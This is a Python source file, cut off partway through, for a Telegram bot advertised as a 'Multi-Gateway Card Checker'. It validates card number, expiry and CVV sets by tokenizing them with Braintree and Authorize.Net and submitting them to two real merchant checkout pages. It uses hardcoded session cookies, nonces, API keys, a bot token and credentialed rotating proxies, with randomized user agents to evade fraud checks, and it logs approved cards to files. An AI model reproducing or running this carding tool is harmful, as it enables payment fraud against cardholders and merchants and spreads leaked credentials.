import time
import random
import os
import requests
import uuid
from urllib.parse import parse_qs, urlparse
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
import logging

# ==================== BOT CONFIGURATION ====================
# CHANGE THIS TO YOUR BOT TOKEN FROM @BotFather
BOT_TOKEN = "7761222369:AAEWRd2AjVi7p0fhLMOLzue-5aKWAYA0OBg"

# AUTHORIZED USER IDS (Leave empty [] to allow all users)
AUTHORIZED_USERS = []  # Example: [123456789, 987654321]

# Admin User IDs
ADMIN_USERS = []  # Example: [123456789]

CREDITS = "@TeamBZxGoku"

# ==================== BRAINTREE CONFIGURATION ====================
BRAINTREE_AUTH_TOKEN = 'Bearer eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3NjQ1Mjg5ODIsImp0aSI6ImZiZGIwYmViLWFjZWQtNGJhNS05ZTI4LTE1MWM2YTUxYWY1ZCIsInN1YiI6InpnbWp6NmJrNHNoc2syemQiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6InpnbWp6NmJrNHNoc2syemQiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0Ijp0cnVlLCJ2ZXJpZnlfd2FsbGV0X2J5X2RlZmF1bHQiOmZhbHNlfSwicmlnaHRzIjpbIm1hbmFnZV92YXVsdCJdLCJzY29wZSI6WyJCcmFpbnRyZWU6VmF1bHQiLCJCcmFpbnRyZWU6Q2xpZW50U0RLIl0sIm9wdGlvbnMiOnsibWVyY2hhbnRfYWNjb3VudF9pZCI6InVuY2xlamltc3dvcm1mYXJtX2luc3RhbnRfMiJ9fQ.A3DWtnvlGGgJhQDHRxGnBA7IKUMijrtiwzQ2eSjKwfLDv7jaCABecmZOmeYh78Bv8fatr7K2EsBxZTZG3ALWmg'

BRAINTREE_COOKIES = {
    'wffn_traffic_source': 'https://web.telegram.org/',
    'wffn_flt': '2025-11-29 13:49:26',
    'wffn_timezone': 'Asia/Calcutta',
    'wffn_is_mobile': 'false',
    'wffn_browser': 'Chrome',
    'wffn_referrer': 'https://web.telegram.org/',
    'wffn_fl_url': '/my-account/add-payment-method/',
    'pys_session_limit': 'true',
    'pys_first_visit': 'true',
    'pysTrafficSource': 'web.telegram.org',
    'pys_landing_page': 'https://unclejimswormfarm.com/my-account/add-payment-method/',
    'last_pys_landing_page': 'https://unclejimswormfarm.com/my-account/add-payment-method/',
    '_fbp': 'fb.1.1764442166999.1505560547',
    '_sn_n': '{"a":{"i":"6a122342-0f42-49c7-a5bc-9d2639ad0431"}}',
    '_privy_8F3EC078DE68D0B68FEBAEF8': '%7B%22uuid%22%3A%2239818072-7917-434b-9136-1b565246f566%22%2C%22variations%22%3A%7B%7D%2C%22country_code%22%3A%22IN%22%2C%22region_code%22%3A%22IN_MH%22%2C%22postal_code%22%3A%22411005%22%7D',
    'pbid': 'bff67a10a5aec92b561200c0e965f937b684931b275b6ea46586b8a402768a13',
    'fkcart_cart_qty': '0',
    'fkcart_cart_total': '%3Cspan%20class%3D%22woocommerce-Price-amount%20amount%22%3E%3Cbdi%3E%3Cspan%20class%3D%22woocommerce-Price-currencySymbol%22%3E%26%2336%3B%3C%2Fspan%3E0.00%3C%2Fbdi%3E%3C%2Fspan%3E',
    'privy_suppress_847549': '1764442179',
    'wordpress_logged_in_85fef195652c1ef4b9475a181a708e91': 'gokubha0099%7C1765651844%7Crod1ZJfUuYXC4Re6yLaaFb5camGGWryVbONEGYqhQVc%7C21992f77af9a5e973a07dd2279a0cf77a20b57e50046d5914b10b173836ac41c',
    'wfwaf-authcookie-b9882bc2976160e9079fcbdfbedc8f68': '162284%7Cother%7Cread%7C3f88db7aeb461623461d785d2472429773cc0212fe0f89d395de2f1b3d1969b0',
    '_sn_a': '{"a":{"s":1764442167136,"l":"https://unclejimswormfarm.com/my-account/add-payment-method/"},"v":"c14dfa9b-bd40-4b83-801a-4825e130ebf8"}',
    'sbjs_migrations': '1418474375998%3D1',
    'sbjs_current_add': 'fd%3D2025-11-29%2019%3A25%3A58%7C%7C%7Cep%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F%7C%7C%7Crf%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F',
    'sbjs_first_add': 'fd%3D2025-11-29%2019%3A25%3A58%7C%7C%7Cep%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F%7C%7C%7Crf%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F',
    'sbjs_current': 'typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29',
    'sbjs_first': 'typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Cplt%3D%28none%29%7C%7C%7Cfmt%3D%28none%29%7C%7C%7Ctct%3D%28none%29',
    'sbjs_udata': 'vst%3D1%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28Windows%20NT%2010.0%3B%20Win64%3B%20x64%29%20AppleWebKit%2F537.36%20%28KHTML%2C%20like%20Gecko%29%20Chrome%2F142.0.0.0%20Safari%2F537.36',
    'pys_start_session': 'true',
    'last_pysTrafficSource': 'direct',
    'SNS': '1',
    '_sn_m': '{"r":{"n":0,"r":"unclejimswormfarm"}}',
    'sbjs_session': 'pgs%3D20%7C%7C%7Ccpg%3Dhttps%3A%2F%2Funclejimswormfarm.com%2Fmy-account%2Fadd-payment-method%2F',
}

BRAINTREE_NONCE_VALUE = '87fdfd1680'

# ==================== AUTHORIZE.NET CONFIGURATION ====================
AUTHORIZE_NET_API_LOGIN = '6mZBDhzx95aq'
AUTHORIZE_NET_CLIENT_KEY = '3b8EBYh2mQ9bZY4mPJvUqWs7D8ut6G2w84yjEfp8ZWSTymb838f3K5QbmZJq3hmx'

AUTHORIZE_COOKIES = {
    'wordpress_logged_in_d92568211e234f8fb43f31b7c9defc77': 'geto%7C1765660176%7ClzmgOK51fzNwTnf3u6qfj9iY4J16e1G510jgCYE2CAh%7C77669d1366f7d0eee8b0de1b07ebe688d6ca4c55ed2ba51c22b49efbcad8dab7',
    'woocommerce_items_in_cart': '1',
    'wp_woocommerce_session_d92568211e234f8fb43f31b7c9defc77': '443%7C%7C1764623446%7C%7C1764619846%7C%7C2f764b2f063e41575afd555f965729c8',
    'woocommerce_cart_hash': 'ed9a2e475409eba9e123e012973fb774',
}

AUTHORIZE_NONCE_VALUE = '6ee722249b'

# ==================== PROXY CONFIGURATION ====================
PROXIES_LIST = [
    {
        'http': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080',
        'https': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080'
    },
    {
        'http': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080',
        'https': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080'
    },
    {
        'http': 'http://pCMUNnNhZWMtrAbO:miJQyLP8hKJK5Ljn@geo.g-w.info:10080',
        'https': 'http://pCMUNnNhZWMtrAbO:miJQyLP8hKJK5Ljn@geo.g-w.info:10080'
    },
    {
        'http': 'http://hBBX9QHF0J8wI5o4:ailicyJ2D1Jen2aH@geo.g-w.info:10080',
        'https': 'http://hBBX9QHF0J8wI5o4:ailicyJ2D1Jen2aH@geo.g-w.info:10080'
    },
    {
        'http': 'http://E8c08jvgd1T3fzMS:cohkzU4yNrfGXXHc@geo.g-w.info:10080',
        'https': 'http://E8c08jvgd1T3fzMS:cohkzU4yNrfGXXHc@geo.g-w.info:10080'
    }
]

USE_PROXIES = True

# Setup logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Statistics
user_stats = {}


def gen_random_user_agent():
    """Generate a random User-Agent string"""
    platforms = ['Windows NT 10.0', 'Windows NT 11.0', 'Macintosh']
    chrome_versions = [f'{random.randint(120, 142)}.0.{random.randint(0, 9999)}.{random.randint(0, 999)}' for _ in range(3)]
    
    platform = random.choice(platforms)
    chrome_version = random.choice(chrome_versions)
    
    return f'Mozilla/5.0 ({platform}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version} Safari/537.36'


def get_random_proxy():
    """Get a random proxy from the proxy list"""
    if USE_PROXIES and PROXIES_LIST:
        proxy = random.choice(PROXIES_LIST)
        logger.info(f"Using proxy: {proxy['http'].split('@')[1]}")
        return proxy
    return None


def parse_card_info(lista):
    """Parse card information from input string"""
    matches = re.findall(r'(\d+)', lista)
    
    if len(matches) >= 4:
        cc = matches[0]
        mes = matches[1].zfill(2)
        ano = matches[2]
        cvv = matches[3]
        
        if len(ano) == 2:
            ano = '20' + ano
        
        return cc, mes, ano, cvv
    
    return None, None, None, None


def generate_session_id():
    """Generate a random session ID"""
    return str(uuid.uuid4())


def escape_html(text):
    """Escape HTML special characters for Telegram"""
    if not isinstance(text, str):
        text = str(text)
    text = text.replace('&', '&amp;')
    text = text.replace('<', '&lt;')
    text = text.replace('>', '&gt;')
    # Remove any remaining HTML tags
    text = re.sub(r'<[^>]+>', '', text)
    return text[:200]  # Limit length


# ==================== BRAINTREE GATEWAY ====================

def get_braintree_nonce(cc, mes, ano, cvv):
    """Get Braintree nonce by tokenizing the card"""
    session_id = generate_session_id()
    
    headers = {
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.6',
        'authorization': BRAINTREE_AUTH_TOKEN,
        'braintree-version': '2018-05-10',
        'content-type': 'application/json',
        'origin': 'https://unclejimswormfarm.com',
        'referer': 'https://unclejimswormfarm.com/',
        'sec-ch-ua': '"Chromium";v="142", "Brave";v="142", "Not_A Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'cross-site',
        'user-agent': gen_random_user_agent(),
    }
    
    json_data = {
        'clientSdkMetadata': {
            'source': 'client',
            'integration': 'custom',
            'sessionId': session_id,
        },
        'query': '''mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
            tokenizeCreditCard(input: $input) {
                token
                creditCard {
                    bin
                    brandCode
                    last4
                    expirationMonth
                    expirationYear
                    binData {
                        prepaid
                        healthcare
                        debit
                        durbinRegulated
                        commercial
                        payroll
                        issuingBank
                        countryOfIssuance
                        productId
                    }
                }
            }
        }''',
        'variables': {
            'input': {
                'creditCard': {
                    'number': cc,
                    'expirationMonth': mes,
                    'expirationYear': ano,
                    'cvv': cvv,
                },
                'options': {
                    'validate': False
                }
            }
        },
        'operationName': 'TokenizeCreditCard'
    }
    
    try:
        proxy = get_random_proxy()
        response = requests.post(
            'https://payments.braintree-api.com/graphql',
            headers=headers,
            json=json_data,
            proxies=proxy,
            timeout=30
        )
        
        result = response.json()
        
        if 'data' in result and 'tokenizeCreditCard' in result['data']:
            token = result['data']['tokenizeCreditCard']['token']
            return token
        else:
            return None
            
    except Exception as e:
        logger.error(f"Error getting Braintree nonce: {str(e)}")
        return None


def check_card_braintree(lista):
    """Check card using Braintree gateway"""
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": "Invalid card format",
            "Took": "0.0",
            "Retries": 0,
            "Gateway": "Braintree"
        }
    
    retry_count = 0
    start_time = time.time()
    
    logger.info(f"[Braintree] Checking card: {cc[:6]}...{cc[-4:]}")
    nonce = get_braintree_nonce(cc, mes, ano, cvv)
    
    if not nonce:
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": "Failed to tokenize card",
            "Took": f"{time.time() - start_time:.1f}",
            "Retries": retry_count,
            "Gateway": "Braintree"
        }
    
    logger.info(f"Got Braintree nonce: {nonce[:20]}...")
    
    headers = {
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'accept-language': 'en-US,en;q=0.6',
        'cache-control': 'max-age=0',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://unclejimswormfarm.com',
        'referer': 'https://unclejimswormfarm.com/my-account/add-payment-method/',
        'sec-ch-ua': '"Chromium";v="142", "Brave";v="142", "Not_A Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-user': '?1',
        'upgrade-insecure-requests': '1',
        'user-agent': gen_random_user_agent(),
    }
    
    data = {
        'payment_method': 'braintree_cc',
        'braintree_cc_nonce_key': nonce,
        'braintree_cc_device_data': '',
        'braintree_cc_3ds_nonce_key': '',
        'braintree_cc_config_data': '{"environment":"production","clientApiUrl":"https://api.braintreegateway.com:443/merchants/zgmjz6bk4shsk2zd/client_api","assetsUrl":"https://assets.braintreegateway.com","analytics":{"url":"https://client-analytics.braintreegateway.com/zgmjz6bk4shsk2zd"},"merchantId":"zgmjz6bk4shsk2zd","venmo":"off","graphQL":{"url":"https://payments.braintree-api.com/graphql","features":["tokenize_credit_cards"]},"applePayWeb":{"countryCode":"US","currencyCode":"USD","merchantIdentifier":"zgmjz6bk4shsk2zd","supportedNetworks":["visa","mastercard","amex","discover"]},"challenges":["cvv"],"creditCards":{"supportedCardTypes":["American Express","Discover","JCB","MasterCard","Visa","UnionPay"]},"threeDSecureEnabled":false,"threeDSecure":null,"androidPay":{"displayName":"Uncle Jims Worm Farm","enabled":true,"environment":"production","googleAuthorizationFingerprint":"eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3NjQ3MDE3NjAsImp0aSI6IjkzMWE0OTliLTE1MDktNDUzMS04N2NlLWZhZDNmODYyMWM1YSIsInN1YiI6InpnbWp6NmJrNHNoc2syemQiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6InpnbWp6NmJrNHNoc2syemQiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0Ijp0cnVlLCJ2ZXJpZnlfd2FsbGV0X2J5X2RlZmF1bHQiOmZhbHNlfSwicmlnaHRzIjpbInRva2VuaXplX2FuZHJvaWRfcGF5Il0sIm9wdGlvbnMiOnt9fQ.hGLrXUvCzc2BVbQtb5_gWKss8JUSwb6RJ2v0a-6TbqN9lgnOvcf9CEi2sMuZxmrXJHDSXASqYrIsF1QkeNMV4Q","paypalClientId":"ATLxCsU3hyoXL6tIuU4X5FH4zBJ7BoD_-BTfhyHrYdFqbzLhqY7GIKNOrpCIPU4WDpdzZ3XUALu6971a","supportedNetworks":["visa","mastercard","amex","discover"]},"payWithVenmo":{"merchantId":"3119910952783315598","accessToken":"access_token$production$zgmjz6bk4shsk2zd$c0462a05c55ebba64c943763ea0be348","environment":"production","enrichedCustomerDataEnabled":false},"paypalEnabled":false}',
        'woocommerce-add-payment-method-nonce': BRAINTREE_NONCE_VALUE,
        '_wp_http_referer': '/my-account/add-payment-method/',
        'woocommerce_add_payment_method': '1',
    }
    
    try:
        proxy = get_random_proxy()
        response = requests.post(
            'https://unclejimswormfarm.com/my-account/add-payment-method/',
            cookies=BRAINTREE_COOKIES,
            headers=headers,
            data=data,
            proxies=proxy,
            timeout=30
        )
        
        result = response.text
        total_time = time.time() - start_time
        
        if "Nice! New payment method added" in result or "Payment method successfully added" in result:
            with open('Braintree_Approved.txt', 'a') as f:
                f.write(lista + '\n')
            
            return {
                "Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅",
                "Response": "Approved - CVV Match",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count,
                "Gateway": "Braintree"
            }
        
        elif "risk_threshold" in result.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Risk Threshold", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Braintree"}
        elif "insufficient" in result.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Insufficient Funds", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Braintree"}
        elif "do not honor" in result.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Do Not Honor", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Braintree"}
        elif "card_declined" in result.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Card Declined", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Braintree"}
        elif "incorrect_cvc" in result.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Incorrect CVV", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Braintree"}
        elif "expired" in result.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Expired Card", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Braintree"}
        else:
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Card Declined", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Braintree"}
    
    except Exception as e:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": f"Error: {str(e)}", "Took": f"{time.time() - start_time:.1f}", "Retries": retry_count, "Gateway": "Braintree"}


# ==================== AUTHORIZE.NET GATEWAY ====================

def check_card_authorize(lista):
    """Check card using Authorize.Net gateway"""
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": "Invalid card format",
            "Took": "0.0",
            "Retries": 0,
            "Gateway": "Authorize.Net"
        }
    
    retry_count = 0
    start_time = time.time()
    
    logger.info(f"[Authorize.Net] Checking card: {cc[:6]}...{cc[-4:]}")
    
    token_id = str(uuid.uuid4())
    expiry_date = f"{mes}{ano}"
    
    headers = {
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.7',
        'Connection': 'keep-alive',
        'Content-Type': 'application/json; charset=UTF-8',
        'Origin': 'https://libik.com',
        'Referer': 'https://libik.com/',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'cross-site',
        'Sec-GPC': '1',
        'User-Agent': gen_random_user_agent(),
        'sec-ch-ua': '"Chromium";v="142", "Brave";v="142", "Not_A Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
    }
    
    json_data = {
        'securePaymentContainerRequest': {
            'merchantAuthentication': {
                'name': AUTHORIZE_NET_API_LOGIN,
                'clientKey': AUTHORIZE_NET_CLIENT_KEY,
            },
            'data': {
                'type': 'TOKEN',
                'id': token_id,
                'token': {
                    'cardNumber': cc,
                    'expirationDate': expiry_date,
                    'cardCode': cvv,
                },
            },
        },
    }
    
    try:
        proxy = get_random_proxy()
        
        response = requests.post(
            'https://api2.authorize.net/xml/v1/request.api',
            headers=headers,
            json=json_data,
            proxies=proxy,
            timeout=30
        )
        
        # Remove UTF-8 BOM if present
        response_text = response.text
        if response_text.startswith('\ufeff'):
            response_text = response_text[1:]
        
        try:
            result = json.loads(response_text)
        except json.JSONDecodeError as e:
            logger.error(f"JSON decode error: {e}")
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": f"API Response Error: {str(e)}",
                "Took": f"{time.time() - start_time:.1f}",
                "Retries": retry_count,
                "Gateway": "Authorize.Net"
            }
        
        if 'opaqueData' in result and 'dataValue' in result['opaqueData']:
            nonce = result['opaqueData']['dataValue']
            logger.info(f"Got Authorize.Net nonce: {nonce[:20]}...")
        else:
            if 'messages' in result:
                error_msg = result['messages']['message'][0]['text'] if 'message' in result['messages'] else 'Unknown error'
                return {
                    "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                    "Response": f"Tokenization failed: {error_msg}",
                    "Took": f"{time.time() - start_time:.1f}",
                    "Retries": retry_count,
                    "Gateway": "Authorize.Net"
                }
            
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Failed to get payment nonce",
                "Took": f"{time.time() - start_time:.1f}",
                "Retries": retry_count,
                "Gateway": "Authorize.Net"
            }
        
        checkout_headers = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'en-US,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://libik.com',
            'priority': 'u=1, i',
            'referer': 'https://libik.com/checkout-2/',
            'sec-ch-ua': '"Chromium";v="142", "Brave";v="142", "Not_A Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'sec-gpc': '1',
            'user-agent': gen_random_user_agent(),
            'x-requested-with': 'XMLHttpRequest',
        }
        
        params = {'wc-ajax': 'checkout'}
        
        data = {
            'billing_first_name': 'John',
            'billing_last_name': 'Doe',
            'billing_company': '',
            'billing_country': 'US',
            'billing_address_1': 'New York',
            'billing_address_2': '',
            'billing_city': 'New York',
            'billing_state': 'NY',
            'billing_postcode': '10080',
            'billing_phone': '+18940854710',
            'billing_email': 'test@example.com',
            'order_comments': '',
            'payment_method': 'authorize_net_cim_credit_card',
            'wc-authorize-net-cim-credit-card-payment-token': '',
            'wc-authorize-net-cim-credit-card-expiry': f'{mes} / {ano[2:]}',
            'wc-authorize-net-cim-credit-card-payment-nonce': nonce,
            'wc-authorize-net-cim-credit-card-payment-descriptor': 'COMMON.ACCEPT.INAPP.PAYMENT',
            'wc-authorize-net-cim-credit-card-last-four': cc[-4:],
            'wc-authorize-net-cim-credit-card-card-type': 'visa',
            'woocommerce-process-checkout-nonce': AUTHORIZE_NONCE_VALUE,
            '_wp_http_referer': '/?wc-ajax=update_order_review',
        }
        
        response = requests.post(
            'https://libik.com/',
            params=params,
            cookies=AUTHORIZE_COOKIES,
            headers=checkout_headers,
            data=data,
            proxies=proxy,
            timeout=30
        )
        
        result_text = response.text
        total_time = time.time() - start_time
        
        try:
            result_json = response.json()
            
            if result_json.get('result') == 'success':
                with open('Authorize_Net_Approved.txt', 'a') as f:
                    f.write(lista + '\n')
                
                return {
                    "Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅",
                    "Response": "Approved - Payment Successful",
                    "Took": f"{total_time:.1f}",
                    "Retries": retry_count,
                    "Gateway": "Authorize.Net"
                }
            
            if 'messages' in result_json:
                error_msg = result_json['messages']
                if isinstance(error_msg, list) and len(error_msg) > 0:
                    error_msg = error_msg[0]
                
                return {
                    "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                    "Response": escape_html(str(error_msg)),
                    "Took": f"{total_time:.1f}",
                    "Retries": retry_count,
                    "Gateway": "Authorize.Net"
                }
        except:
            pass
        
        # Check text response for common errors and escape HTML
        if "insufficient" in result_text.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Insufficient Funds", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Authorize.Net"}
        elif "declined" in result_text.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Card Declined", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Authorize.Net"}
        elif "expired" in result_text.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Expired Card", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Authorize.Net"}
        elif "invalid" in result_text.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Invalid Card", "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Authorize.Net"}
        else:
            # Extract and escape any error message from HTML
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": escape_html(result_text), "Took": f"{total_time:.1f}", "Retries": retry_count, "Gateway": "Authorize.Net"}
    
    except Exception as e:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": f"Error: {str(e)}", "Took": f"{time.time() - start_time:.1f}", "Retries": retry_count, "Gateway": "Authorize.Net"}


# ==================== TELEGRAM BOT HANDLERS ====================

def is_authorized(user_id):
    """Check if user is authorized"""
    if not AUTHORIZED_USERS:
        return True
    return user_id in AUTHORIZED_USERS or user_id in ADMIN_USERS


def update_stats(user_id, status, gateway):
    """Update user statistics"""
    if user_id not in user_stats:
        user_stats[user_id] = {
            "total": 0, "approved": 0, "declined": 0,
            "braintree": {"total": 0, "approved": 0},
            "authorize": {"total": 0, "approved": 0}
        }
    
    user_stats[user_id]["total"] += 1
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in status:
        user_stats[user_id]["approved"] += 1
    else:
        user_stats[user_id]["declined"] += 1
    
    gateway_key = "braintree" if gateway == "Braintree" else "authorize"
    user_stats[user_id][gateway_key]["total"] += 1
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in status:
        user_stats[user_id][gateway_key]["approved"] += 1


async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    user = update.effective_user
    user_id = user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ <b>Unauthorized Access</b>\n\nContact admin for access.", parse_mode='HTML')
        return
    
    welcome_message = (
        f"👋 <b>Welcome {user.first_name}!</b>\n\n"
        f"🔐 <b>Multi-Gateway Card Checker</b>\n"
        f"👨‍💻 <b>Credits:</b> {CREDITS}\n\n"
        f"💳 <b>Available Gateways:</b>\n"
        f"• Braintree - Use <code>/chk</code>\n"
        f"• Authorize.Net - Use <code>/at</code>\n\n"
        f"📝 <b>How to use:</b>\n"
        f"• <code>/chk CC|MM|YY|CVV</code> - Check via Braintree\n"
        f"• <code>/at CC|MM|YY|CVV</code> - Check via Authorize.Net\n\n"
        f"📊 <b>Other Commands:</b>\n"
        f"• /stats - View your statistics\n"
        f"• /help - Show help message\n\n"
        f"⚡ <b>Status:</b> Online & Ready!"
    )
    
    await update.message.reply_text(welcome_message, parse_mode='HTML')


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /help command"""
    help_text = (
        "📚 <b>Multi-Gateway Card Checker Help</b>\n\n"
        "🔹 <b>Card Format:</b>\n"
        "<code>4532015112830366|12|2025|123</code>\n\n"
        "🔹 <b>Braintree Gateway:</b>\n"
        "• Command: <code>/chk CC|MM|YY|CVV</code>\n"
        "• Example: <code>/chk 4532015112830366|12|2025|123</code>\n"
        "• Saves to: Braintree_Approved.txt\n\n"
        "🔹 <b>Authorize.Net Gateway:</b>\n"
        "• Command: <code>/at CC|MM|YY|CVV</code>\n"
        "• Example: <code>/at 5425233430109903|06|2026|456</code>\n"
        "• Saves to: Authorize_Net_Approved.txt\n\n"
        "🔹 <b>Supported Formats:</b>\n"
        "• CC|MM|YYYY|CVV\n"
        "• CC|MM|YY|CVV\n"
        "• CC MM YYYY CVV\n"
        "• CC/MM/YYYY/CVV\n\n"
        "🔹 <b>Commands:</b>\n"
        "• /start - Start the bot\n"
        "• /chk [card] - Check via Braintree\n"
        "• /at [card] - Check via Authorize.Net\n"
        "• /stats - View statistics\n"
        "• /help - This message\n\n"
        f"👨‍💻 <b>Credits:</b> {CREDITS}"
    )
    
    await update.message.reply_text(help_text, parse_mode='HTML')


async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stats command"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    stats = user_stats.get(user_id, {
        "total": 0, "approved": 0, "declined": 0,
        "braintree": {"total": 0, "approved": 0},
        "authorize": {"total": 0, "approved": 0}
    })
    
    stats_message = (
        "📊 <b>Your Statistics</b>\n\n"
        f"📈 <b>Overall:</b>\n"
        f"• Total Checked: {stats['total']}\n"
        f"• Approved: {stats['approved']}\n"
        f"• Declined: {stats['declined']}\n"
